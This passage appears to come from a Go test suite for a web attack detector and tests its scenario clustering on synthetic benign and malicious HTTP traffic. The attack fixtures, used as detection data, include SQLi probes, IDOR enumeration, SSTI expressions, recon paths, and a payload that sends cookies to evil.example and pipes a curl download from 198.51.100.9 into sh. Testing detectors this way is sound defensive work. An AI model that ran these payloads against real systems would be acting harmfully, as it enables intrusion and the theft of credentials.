			LatencyMs:   18,
		}
		_, obs, err := d.ObserveResultInto([]byte(raw), cfg, nil, w, HTTPInputComplete, meta)
		if err != nil {
			t.Fatal(err)
		}
		assess := sc.ObserveLive(obs)
		if assess.Signals&StateSignalSequentialIDOR != 0 {
			rogueSignal = true
		}
	}
	snaps := sc.Snapshot(1)
	for _, s := range snaps {
		if s.View == ClusterViewActor && s.Count == 18 {
			rogueMono = s.IntIDMonotonicRatio
		}
	}
	if rogueMono < .90 || !rogueSignal {
		t.Fatalf("rogue sequential IDOR actor failed: mono=%.3f signal=%v", rogueMono, rogueSignal)
	}
	checkedRoute := 0
	for _, s := range snaps {
		if s.View != ClusterViewRouteShape || s.Count < 80 {
			continue
		}
		checkedRoute++
		t.Logf("[premodel-nil-nat] shared route key=%016x parent=%016x count=%d actors=%d mono=%.3f",
			s.Key, s.ParentRouteKey, s.Count, s.UniqueActors, s.IntIDMonotonicRatio)
		if s.IntIDMonotonicRatio != 0 {
			t.Fatalf("shared multi-user route IntIDMonotonicRatio=%.3f want 0.0 (view=%d key=%016x count=%d)",
				s.IntIDMonotonicRatio, s.View, s.Key, s.Count)
		}
	}
	if checkedRoute == 0 {
		for _, s := range snaps {
			if s.View == ClusterViewRouteShape {
				t.Logf("[premodel-nil-nat] route key=%016x parent=%016x count=%d mono=%.3f actors=%d",
					s.Key, s.ParentRouteKey, s.Count, s.IntIDMonotonicRatio, s.UniqueActors)
			}
		}
		t.Fatal("shared multi-user RouteShape cluster (count=80) not found")
	}
	t.Logf("[premodel-nil-nat] nil-workspace parity=100%% employees=20 distinctActorKeys=%d routeClusters=%d rogueActorMono=%.3f sequentialIDOR=%v",
		len(uniqueEmployeeKeys), checkedRoute, rogueMono, rogueSignal)
}

type pmReqSpec struct {
	raw     string
	addr    string
	status  int
	latency float64
	tsNs    int64
	tls     *TLSInfo
}

func pmHTTPGet(path, host, headers string) string {
	return "GET " + path + " HTTP/1.1\r\nHost: " + host + "\r\n" + headers + "\r\n"
}

func pmHTTPPost(path, host, headers, body string) string {
	return "POST " + path + " HTTP/1.1\r\nHost: " + host + "\r\n" + headers +
		"Content-Length: " + fmt.Sprint(len(body)) + "\r\n\r\n" + body
}

func pmRunHTTPRequests(t *testing.T, d *HTTPDetector, cfg HTTPMultiConfig, w *HTTPRegionWorkspace, sc *StateClusterer, salt [32]byte, reqs []pmReqSpec) ([]StateObservation, []StateLiveAssessment) {
	t.Helper()
	obsList := make([]StateObservation, 0, len(reqs))
	assessList := make([]StateLiveAssessment, 0, len(reqs))
	for i, r := range reqs {
		meta := ObserveMeta{
			RecordID:    uint64(i + 1),
			TimestampNs: r.tsNs,
			TenantSalt:  salt,
			ClientAddr:  netip.MustParseAddr(r.addr),
			TLS:         r.tls,
			StatusCode:  r.status,
			LatencyMs:   r.latency,
		}
		_, obs, err := d.ObserveResultInto([]byte(r.raw), cfg, nil, w, HTTPInputComplete, meta)
		if err != nil {
			t.Fatalf("scenario request #%d ObserveResultInto: %v", i, err)
		}
		assess := sc.ObserveLive(obs)
		obsList = append(obsList, obs)
		assessList = append(assessList, assess)
	}
	return obsList, assessList
}

func pmFindSummary(snaps []StateClusterSummary, view ClusterViewKind, key uint64) (StateClusterSummary, bool) {
	for _, s := range snaps {
		if s.View == view && s.Key == key {
			return s, true
		}
	}
	return StateClusterSummary{}, false
}

func pmClusterVecL2(a, b ClusterVec) float64 {
	var sum float64
	for i := 0; i < ClusterFeatureDim; i++ {
		d := float64(a[i] - b[i])
		sum += d * d
	}
	return math.Sqrt(sum)
}

func TestPreModel96dClusterVecHealthAndSeparabilityAudit(t *testing.T) {
	d, err := DefaultHTTPDetector()
	if err != nil {
		t.Fatal(err)
	}
	cfg, err := DefaultHTTPScreenConfig()
	if err != nil {
		t.Fatal(err)
	}
	salt := pmTestSalt()
	baseNs := int64(1_700_200_000_000) * int64(time.Millisecond)
	w := new(HTTPRegionWorkspace)
	defer w.Close()

	type labeledSummary struct {
		scenario string
		benign   bool
		summary  StateClusterSummary
	}
	var all []labeledSummary
	run := func(name string, benign bool, sc *StateClusterer, reqs []pmReqSpec) ([]StateClusterSummary, []StateLiveAssessment) {
		_, assess := pmRunHTTPRequests(t, d, cfg, w, sc, salt, reqs)
		snaps := sc.Snapshot(1)
		if len(snaps) == 0 {
			t.Fatalf("scenario %s produced no StateClusterSummary snapshots", name)
		}
		for _, s := range snaps {
			all = append(all, labeledSummary{scenario: name, benign: benign, summary: s})
		}
		return snaps, assess
	}

	// 1. Benign multi-user business routes.
	var reqs1 []pmReqSpec
	for i := 0; i < 64; i++ {
		u := i % 8
		cookie := fmt.Sprintf("connect.sid=s%%3Apmbiz%02d%%3D%%3D; _ga=GA1.2.%d.%d", u, 100+i, 500+u)
		headers := "User-Agent: " + pmBrowserUA + "\r\nAccept-Language: en-US,en;q=0.9\r\nAccept: application/json\r\nCookie: " + cookie + "\r\n" +
			"Referer: https://portal.example.com/search?q=%E4%BC%81%E4%B8%9A%E6%8A%A5%E8%A1%A8\r\n"
		var raw string
		switch i % 4 {
		case 0:
			raw = pmHTTPGet("/api/v1/catalog/search?q=handbook&page=2", "portal.example.com", headers)
		case 1:
			body := fmt.Sprintf(`{"item_id":%d,"qty":2}`, 100+i)
			raw = pmHTTPPost("/api/v1/cart/items", "portal.example.com", headers+"Content-Type: application/json\r\n", body)
		case 2:
			raw = pmHTTPGet("/api/v1/orgs/42/reports/2026-summary", "portal.example.com", headers)
		default:
			body, _ := json.Marshal(map[string]any{
				"article_id": 20000 + i,
				"title":      fmt.Sprintf("Operations guide %d", i),
				"content":    "The quarterly operations guide reviews safe deployment checks and clean service metrics for regional teams.",
			})
			raw = pmHTTPPost("/cms/articles/save", "portal.example.com", headers+"Content-Type: application/json\r\n", string(body))
		}
		reqs1 = append(reqs1, pmReqSpec{
			raw: raw, addr: fmt.Sprintf("203.0.113.%d", 50+u), status: 200, latency: 20,
			tsNs: baseNs + int64(i)*int64(120*time.Millisecond),
		})
	}
	sc1 := NewStateClusterer(DefaultStateClusterConfig())
	snaps1, assess1 := run("benign-multi-user-business-routes", true, sc1, reqs1)
	for i, a := range assess1 {
		if a.Action == StateActionEscalateBlock {
			t.Fatalf("benign business route request #%d blocked: %+v", i, a)
		}
	}
	_ = snaps1

	// 2. Benign corporate NAT users cycling auto-increment order IDs.
	var reqs2 []pmReqSpec
	for i := 0; i < 80; i++ {
		u := i % 20
		cookie := fmt.Sprintf("connect.sid=s%%3Apmnat%02d%%3D%%3D; _ga=GA1.2.%d.%d; prev_url=https%%3A%%2F%%2Fportal.example.com%%2Fhome", u, 9000+i, 800+u)
		headers := "User-Agent: " + pmBrowserUA + "\r\nAccept-Language: en-US,en;q=0.9\r\nAccept: application/json\r\nCookie: " + cookie + "\r\n" +
			"Referer: https://portal.example.com/search?q=%E4%BC%81%E4%B8%9A%E6%8A%A5%E8%A1%A8\r\n"
		raw := pmHTTPGet(fmt.Sprintf("/api/v1/orders/%d", 50001+i), "orders.example.com", headers)
		reqs2 = append(reqs2, pmReqSpec{
			raw: raw, addr: "198.51.100.10", status: 200, latency: 18,
			tsNs: baseNs + int64(100+i)*int64(150*time.Millisecond),
		})
	}
	sc2 := NewStateClusterer(DefaultStateClusterConfig())
	snaps2, assess2 := run("benign-corporate-nat-users", true, sc2, reqs2)
	natActorKeys := map[uint64]bool{}
	for _, a := range assess2 {
		if a.Action == StateActionEscalateBlock {
			t.Fatalf("benign corporate NAT request blocked: %+v", a)
		}
		natActorKeys[a.Refs.ActorKey] = true
	}
	if len(natActorKeys) != 20 {
		t.Fatalf("benign corporate NAT ActorKeys=%d want 20", len(natActorKeys))
	}
	for _, s := range snaps2 {
		if s.View == ClusterViewRouteShape && s.Count >= 20 && s.IntIDMonotonicRatio != 0 {
			t.Fatalf("benign corporate NAT shared route mono=%.3f want 0.0", s.IntIDMonotonicRatio)
		}
	}

	// 3. Sub-threshold blind SQLi actor.
	sqliQ := []string{
		"notebook", "notebook%27", "notebook%27%27", "notebook%27+AND+1%3D1--",
		"notebook%27+AND+1%3D2--", "notebook%27+OR+%27a%27%3D%27b",
		"notebook%27%29+AND+77%3D77--", "notebook",
	}
	var reqs3 []pmReqSpec
	for i, q := range sqliQ {
		headers := "User-Agent: " + pmBrowserUA + "\r\nAccept: application/json\r\nCookie: connect.sid=s%3AblindAttacker99%3D\r\n"
		raw := pmHTTPGet("/api/v1/catalog?category=books&q="+q, "shop.example.com", headers)
		reqs3 = append(reqs3, pmReqSpec{
			raw: raw, addr: "198.51.100.21", status: 200, latency: 25,
			tsNs: baseNs + int64(300+i)*int64(3500*time.Millisecond),
		})
	}
	sc3 := NewStateClusterer(DefaultStateClusterConfig())
	snaps3, assess3 := run("subthreshold-blind-sqli-actor", false, sc3, reqs3)
	blindKey := assess3[len(assess3)-1].Refs.ActorKey
	blindSignal := false
	for _, a := range assess3 {
		if a.Signals&StateSignalBlindProbe != 0 {
			blindSignal = true
		}
	}
	if !blindSignal {
		t.Fatal("sub-threshold blind SQLi scenario did not trigger StateSignalBlindProbe")
	}
	blindSummary, ok := pmFindSummary(snaps3, ClusterViewActor, blindKey)
	if !ok {
		t.Fatal("blind SQLi actor summary missing")
	}

	// 4. Sequential BOLA/IDOR actor.
	var reqs4 []pmReqSpec
	for i := 0; i < 18; i++ {
		headers := "User-Agent: " + pmBrowserUA + "\r\nAccept: application/json\r\nCookie: connect.sid=s%3Apmidor%3D%3D\r\n"
		raw := pmHTTPGet(fmt.Sprintf("/api/v1/orgs/42/orders/%d", 90001+i), "orders.example.com", headers)
		reqs4 = append(reqs4, pmReqSpec{
			raw: raw, addr: "198.51.100.22", status: 200, latency: 18,
			tsNs: baseNs + int64(400+i)*int64(180*time.Millisecond),
		})
	}
	sc4 := NewStateClusterer(DefaultStateClusterConfig())
	snaps4, assess4 := run("sequential-bola-idor-actor", false, sc4, reqs4)
	idorKey := assess4[len(assess4)-1].Refs.ActorKey
	idorSignal := false
	for _, a := range assess4 {
		if a.Signals&StateSignalSequentialIDOR != 0 {
			idorSignal = true
		}
	}
	if !idorSignal {
		t.Fatal("sequential BOLA/IDOR scenario did not trigger StateSignalSequentialIDOR")
	}
	idorSummary, ok := pmFindSummary(snaps4, ClusterViewActor, idorKey)
	if !ok || idorSummary.IntIDMonotonicRatio < .90 {
		t.Fatalf("IDOR actor summary missing or mono low: ok=%v mono=%.3f", ok, idorSummary.IntIDMonotonicRatio)
	}

	// 5. Credential stuffing actor on one IP.
	var reqs5 []pmReqSpec
	for i := 0; i < 36; i++ {
		token := fmt.Sprintf("eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJ1c2Vy%dIn0.sig%016x", i, uint64(i)*0x9e3779b97f4a7c15)
		headers := "Authorization: Bearer " + token + "\r\nUser-Agent: python-requests/2.31.0\r\nAccept: application/json\r\n"
		raw := pmHTTPGet("/api/v1/account/me", "api.example.com", headers)
		reqs5 = append(reqs5, pmReqSpec{
			raw: raw, addr: "198.51.100.44", status: 401, latency: 22,
			tsNs: baseNs + int64(600+i)*int64(140*time.Millisecond),
		})
	}
	sc5 := NewStateClusterer(DefaultStateClusterConfig())
	snaps5, assess5 := run("credential-stuffing-ip", false, sc5, reqs5)
	stuffKey := assess5[len(assess5)-1].Refs.ActorKey
	stuffSignal := false
	for _, a := range assess5 {
		if a.Signals&StateSignalCredentialStuffing != 0 {
			stuffSignal = true
		}
	}
	if !stuffSignal {
		t.Fatal("credential stuffing scenario did not trigger StateSignalCredentialStuffing")
	}
	stuffSummary, ok := pmFindSummary(snaps5, ClusterViewActor, stuffKey)
	if !ok {
		t.Fatal("credential stuffing actor summary missing")
	}

	// 6. Distributed 35-IP SSTI campaign.
	sstiExprs := []string{
		"%7B%7B7*7%7D%7D", "%7B%7B8*9%7D%7D", "%7B%7B9*9%7D%7D",
		"%7B%7B7*%277%27%7D%7D", "%24%7B7*7%7D", "%7B%7Bconfig%7D%7D",
	}
	var reqs6 []pmReqSpec
	for i := 0; i < 35; i++ {
		headers := "User-Agent: python-httpx/0.27.0\r\nAccept: */*\r\nAccept-Encoding: gzip, deflate\r\nConnection: keep-alive\r\n"
		if i%4 == 0 {
			headers += fmt.Sprintf("X-Trace-Id: trace-%02d\r\n", i)
		}
		if i%3 == 1 {
			headers += "Cache-Control: no-cache\r\n"
		}
		path := fmt.Sprintf("/render/preview?tpl=%s&node=%d", sstiExprs[i%len(sstiExprs)], i)
		raw := pmHTTPGet(path, "render.example.com", headers)
		reqs6 = append(reqs6, pmReqSpec{
			raw: raw, addr: fmt.Sprintf("10.5.%d.7", i+1), status: 200, latency: 12,
			tsNs: baseNs + int64(900+i)*int64(700*time.Millisecond),
		})
	}
	sc6 := NewStateClusterer(DefaultStateClusterConfig())
	snaps6, assess6 := run("distributed-35ip-ssti-campaign", false, sc6, reqs6)
	campKey := assess6[len(assess6)-1].Refs.CampaignKey
	campSignal := false
	for _, a := range assess6 {
		if a.Signals&StateSignalDistributedCampaign != 0 {
			campSignal = true
		}
	}
	if !campSignal || campKey == 0 {
		t.Fatalf("distributed campaign scenario failed: signal=%v key=%016x", campSignal, campKey)
	}
	campSummary, ok := pmFindSummary(snaps6, ClusterViewCampaign, campKey)
	if !ok || campSummary.UniqueActors < 30 {
		t.Fatalf("campaign summary missing/actors low: ok=%v actors=%d", ok, campSummary.UniqueActors)
	}

	// 7. Rare-route exploit outlier against benign CMS parent route.
	exploitContent := "<script>fetch('https://evil.example/steal?c='+document.cookie)</script>'; UNION SELECT username,password FROM users WHERE '1'='1'; $(curl -s http://198.51.100.9/p.sh|sh); {{7*7}}"
	var reqs7 []pmReqSpec
	for i := 0; i < 24; i++ {
		u := i % 6
		cookie := fmt.Sprintf("connect.sid=s%%3Apmcms%02d%%3D%%3D", u)
		headers := "User-Agent: " + pmBrowserUA + "\r\nAccept-Language: en-US,en;q=0.9\r\nAccept: application/json\r\nCookie: " + cookie + "\r\nContent-Type: application/json\r\n"
		topic := fmt.Sprintf("Operational topic %d", i%8)
		content := fmt.Sprintf("# %s Guide\n\nThis article documents the %s workflow and explains how production teams verify deployment steps safely.\n\n```sql\nSELECT id, title FROM articles WHERE author_id = %d;\n```\n", topic, topic, 100+i)
		body, _ := json.Marshal(map[string]any{"article_id": 20000 + i, "title": topic + " Note", "content": content})
		raw := pmHTTPPost("/cms/articles/save", "cms.example.com", headers, string(body))
		reqs7 = append(reqs7, pmReqSpec{
			raw: raw, addr: "203.0.113.77", status: 200, latency: 35,
			tsNs: baseNs + int64(1200+i)*int64(90*time.Millisecond),
		})
	}
	for i := 0; i < 2; i++ {
		headers := fmt.Sprintf("User-Agent: %s\r\nAccept-Language: en-US,en;q=0.9\r\nAccept: application/json\r\nCookie: connect.sid=s%%3Apmexploit%d%%3D%%3D\r\nContent-Type: application/json\r\n", pmBrowserUA, i)
		body, _ := json.Marshal(map[string]any{"article_id": 90001, "title": "x", "content": exploitContent})
		raw := pmHTTPPost("/cms/articles/save", "cms.example.com", headers, string(body))
		reqs7 = append(reqs7, pmReqSpec{
			raw: raw, addr: "203.0.113.77", status: 200, latency: 35,
			tsNs: baseNs + int64(1400+i)*int64(120*time.Millisecond),
		})
	}
	sc7 := NewStateClusterer(DefaultStateClusterConfig())
	snaps7, assess7 := run("rare-route-exploit-outlier", false, sc7, reqs7)
	rareSignal := false
	for _, a := range assess7 {
		if a.Signals&StateSignalRareRouteOutlier != 0 {
			rareSignal = true
		}
	}
	if !rareSignal {
		t.Fatal("rare-route exploit scenario did not trigger StateSignalRareRouteOutlier")
	}
	rareRouteKey := assess7[len(assess7)-1].Refs.RouteKey
	rareSummary, ok := pmFindSummary(snaps7, ClusterViewRouteShape, rareRouteKey)
	if !ok || rareSummary.Count != 2 {
		t.Fatalf("rare-route exploit summary missing/count: ok=%v count=%d key=%016x", ok, rareSummary.Count, rareRouteKey)
	}

	// 8. AI-agent recon actor with AI cadence.
	aiPaths := []string{
		"/.well-known/openapi.json", "/api/v1/schema", "/graphql", "/admin/config",
		"/api/v1/users", "/api/v1/orders", "/debug/vars", "/actuator/env",
		"/.git/config", "/server-status",
	}
	aiIAT := []int64{1800, 2400, 1900, 3100, 2200, 2700, 2000, 3000, 2100, 2600, 2300}
	aiTime := baseNs + int64(5*time.Second)
	var reqs8 []pmReqSpec
	for i := 0; i < 12; i++ {
		if i > 0 {
			aiTime += aiIAT[i-1] * int64(time.Millisecond)
		}
		headers := "User-Agent: python-httpx/0.27.0 claude-agent\r\nAccept: application/json\r\n"
		raw := pmHTTPGet(aiPaths[i%len(aiPaths)], "target.example.com", headers)
		reqs8 = append(reqs8, pmReqSpec{
			raw: raw, addr: "198.51.100.70", status: 200, latency: 25, tsNs: aiTime,
		})
	}
	sc8 := NewStateClusterer(DefaultStateClusterConfig())
	snaps8, assess8 := run("ai-agent-cadence-actor", false, sc8, reqs8)
	aiKey := assess8[len(assess8)-1].Refs.ActorKey
	aiSignal := false
	for _, a := range assess8 {
		if a.Signals&StateSignalAutomatedCadence != 0 {
			aiSignal = true
		}
	}
	if !aiSignal {
		t.Fatal("AI-agent scenario did not trigger StateSignalAutomatedCadence")
	}
	aiSummary, ok := pmFindSummary(snaps8, ClusterViewActor, aiKey)
	if !ok {
		t.Fatal("AI-agent actor summary missing")
	}

	// 9. C2 beacon actor with self-signed TLS and beacon cadence.
	c2TLS := &TLSInfo{
		Present: true, Version: 0x0303, CipherCount: 4, ExtensionCount: 4,
		HasGREASE: false, ALPN: "http/1.1", SNI: "xk9q2m7z8v4n1p.biz", SelfSignedOrBad: true,
	}
	c2IAT := []int64{5120, 4580, 5440, 4650, 5350, 4720, 5280, 4600, 5400, 4800, 5200, 4700}
	c2Time := baseNs + int64(45*time.Second)
	var reqs9 []pmReqSpec
	for i := 0; i < 12; i++ {
		if i > 0 {
			c2Time += c2IAT[i-1] * int64(time.Millisecond)
		}
		headers := "User-Agent: Mozilla/5.0\r\nAccept: */*\r\n"
		raw := pmHTTPGet("/pixel/sync", "xk9q2m7z8v4n1p.biz", headers)
		reqs9 = append(reqs9, pmReqSpec{
			raw: raw, addr: "203.0.113.88", status: 200, latency: 30, tsNs: c2Time, tls: c2TLS,
		})
	}
	sc9 := NewStateClusterer(DefaultStateClusterConfig())
	snaps9, assess9 := run("c2-beacon-actor", false, sc9, reqs9)
	c2Key := assess9[len(assess9)-1].Refs.ActorKey
	c2Signal := false
	for _, a := range assess9 {
		if a.Signals&StateSignalAutomatedCadence != 0 {
			c2Signal = true
		}
	}
	if !c2Signal {
		t.Fatal("C2 beacon scenario did not trigger StateSignalAutomatedCadence")
	}
	c2Summary, ok := pmFindSummary(snaps9, ClusterViewActor, c2Key)
	if !ok {
		t.Fatal("C2 beacon actor summary missing")
	}

	// Health assertions on every collected 96d ClusterVec.
	if len(all) == 0 {
		t.Fatal("no cluster summaries collected")
	}
	benignEntries := make([]labeledSummary, 0)
	cardsChecked := 0
	for _, e := range all {
		s := e.summary
		for i := 0; i < ClusterFeatureDim; i++ {
			x := s.Features[i]
			if math.IsNaN(float64(x)) || math.IsInf(float64(x), 0) {
				t.Fatalf("%s view=%d key=%016x feature[%d]=%v is NaN/Inf", e.scenario, s.View, s.Key, i, x)
			}
			if x < 0 || x > 1 {
				t.Fatalf("%s view=%d key=%016x feature[%d]=%v outside [0,1]", e.scenario, s.View, s.Key, i, x)
			}
		}
		if s.UniqueActors > s.Count || s.UniqueRoutes > s.Count ||
			s.UniqueTargets > s.Count || s.UniqueFocusVals > s.Count {
			t.Fatalf("%s cardinality exceeds count: count=%d actors=%d routes=%d targets=%d focusVals=%d",
				e.scenario, s.Count, s.UniqueActors, s.UniqueRoutes, s.UniqueTargets, s.UniqueFocusVals)
		}
		cardsChecked++
		if s.View != ClusterViewRouteShape {
			if s.Features[DimClusterParentReqShare] != 1.0 || s.Features[DimClusterParentActorShare] != 1.0 {
				t.Fatalf("%s symmetry failed non-route view=%d reqShare=%g actorShare=%g",
					e.scenario, s.View, s.Features[DimClusterParentReqShare], s.Features[DimClusterParentActorShare])
			}
		}
		if e.benign {
			benignEntries = append(benignEntries, e)
		}
	}
	if len(benignEntries) == 0 {
		t.Fatal("no benign baseline clusters collected")
	}

	// Monotonic constraint sanity.
	specs := AllClusterDimSpecs()
	noneDims := []int{
		DimClusterMeanActionMutability, DimClusterMeanDynSlotNumeric, DimClusterMeanContainerComplexity,
		DimClusterMeanBizAuthSensitive, DimClusterMeanBizContentIO, DimClusterMeanFocusEntropy,
		DimClusterStdFocusEntropy, DimClusterVolumeLog, DimClusterRouteDiversity,
		DimClusterTargetDiversity, DimClusterFocusValDiversity, DimClusterActorSpreadLog,
		DimClusterIATRegularity,
	}
	for _, dim := range noneDims {
		if specs[dim].Monotonic != ClusterMonotonicNone {
			t.Fatalf("spec[%d] %s monotonic=%d want ClusterMonotonicNone(0)", dim, specs[dim].Name, specs[dim].Monotonic)
		}
	}
	posDims := []int{
		DimClusterMeanAutomationTool, DimClusterMeanProxyHopAnomaly, DimClusterMeanFocusSymbolDensity,
		DimClusterMeanFocusQuoteImbalance, DimClusterMeanPrimaryRisk, DimClusterStdMaxAttackCue,
		DimClusterPeakCueSQLi, DimClusterSpikeCueSQLi, DimClusterParentDevS1,
		DimClusterSharedIPSessionLog, DimClusterIntIDMonotonicity, DimClusterAlertRatio,
		DimClusterEncodingDiversity, DimClusterTimingBeaconAICadence,
	}
	for _, dim := range posDims {
		if specs[dim].Monotonic != ClusterMonotonicPos {
			t.Fatalf("spec[%d] %s monotonic=%d want +1", dim, specs[dim].Name, specs[dim].Monotonic)
		}
	}
	negDims := []int{
		DimClusterMeanBrowserNegotiation, DimClusterMeanTLSStackCoherence, DimClusterMeanFocusProseNat,
		DimClusterMeanGenreProse, DimClusterMeanGenreCodeJS, DimClusterMeanGenreMarkupHTML,
		DimClusterMeanGenreCleanStructCfg, DimClusterMeanCtxResolvedConf, DimClusterAllMayResolveBenign,
	}
	for _, dim := range negDims {
		if specs[dim].Monotonic != ClusterMonotonicNeg {
			t.Fatalf("spec[%d] %s monotonic=%d want -1", dim, specs[dim].Name, specs[dim].Monotonic)
		}
	}

	type attackArchetype struct {
		name string
		s    StateClusterSummary
	}
	attacks := []attackArchetype{
		{"subthreshold-blind-sqli-actor", blindSummary},
		{"sequential-bola-idor-actor", idorSummary},
		{"credential-stuffing-ip", stuffSummary},
		{"distributed-35ip-ssti-campaign", campSummary},
		{"rare-route-exploit-outlier", rareSummary},
		{"ai-agent-cadence-actor", aiSummary},
		{"c2-beacon-actor", c2Summary},
	}

	t.Logf("[premodel-96d] health: summaries=%d benignBaselines=%d cardinalityBounds=%d NaN=0 rangeViolations=0 symmetryViolations=0", len(all), len(benignEntries), cardsChecked)
	t.Logf("[premodel-96d] %-32s %-5s %-6s %-6s %-8s %-6s %-8s %-8s", "scenario", "view", "count", "actors", "mono", "alert", "riskMean", "actorLog")
	for _, e := range all {
		s := e.summary
		t.Logf("[premodel-96d] %-32s %-5d %-6d %-6d %-8.3f %-6d %-8.3f %-8.3f",
			e.scenario, s.View, s.Count, s.UniqueActors, s.IntIDMonotonicRatio, s.AlertCount,
			s.Features[DimClusterMeanPrimaryRisk], s.Features[DimClusterActorSpreadLog])
	}
	t.Logf("[premodel-96d] %-32s %-8s %-8s %-32s %-8s", "attackArchetype", "minL2", "maxFeat", "nearestBenign", "nearestView")
	minMargin := math.Inf(1)
	for _, atk := range attacks {
		nearestDist := math.Inf(1)
		nearestFeat := float64(0)
		nearestName := ""
		nearestView := ClusterViewKind(0)
		for _, ben := range benignEntries {
			dist := pmClusterVecL2(atk.s.Features, ben.summary.Features)
			var maxFeat float64
			for i := 0; i < ClusterFeatureDim; i++ {
				d := math.Abs(float64(atk.s.Features[i] - ben.summary.Features[i]))
				if d > maxFeat {
					maxFeat = d
				}
			}
			if dist < nearestDist {
				nearestDist = dist
				nearestFeat = maxFeat
				nearestName = ben.scenario
				nearestView = ben.summary.View
			}
		}
		if nearestDist < minMargin {
			minMargin = nearestDist
		}
		t.Logf("[premodel-96d] %-32s %-8.3f %-8.3f %-32s %-8d",
			atk.name, nearestDist, nearestFeat, nearestName, nearestView)
		if nearestDist <= .45 {
			t.Fatalf("attack archetype %s L2 margin %.3f <= 0.45 vs benign %s", atk.name, nearestDist, nearestName)
		}
	}
	t.Logf("[premodel-96d] minimum attack-vs-benign L2 margin=%.3f (>0.45 required)", minMargin)
}
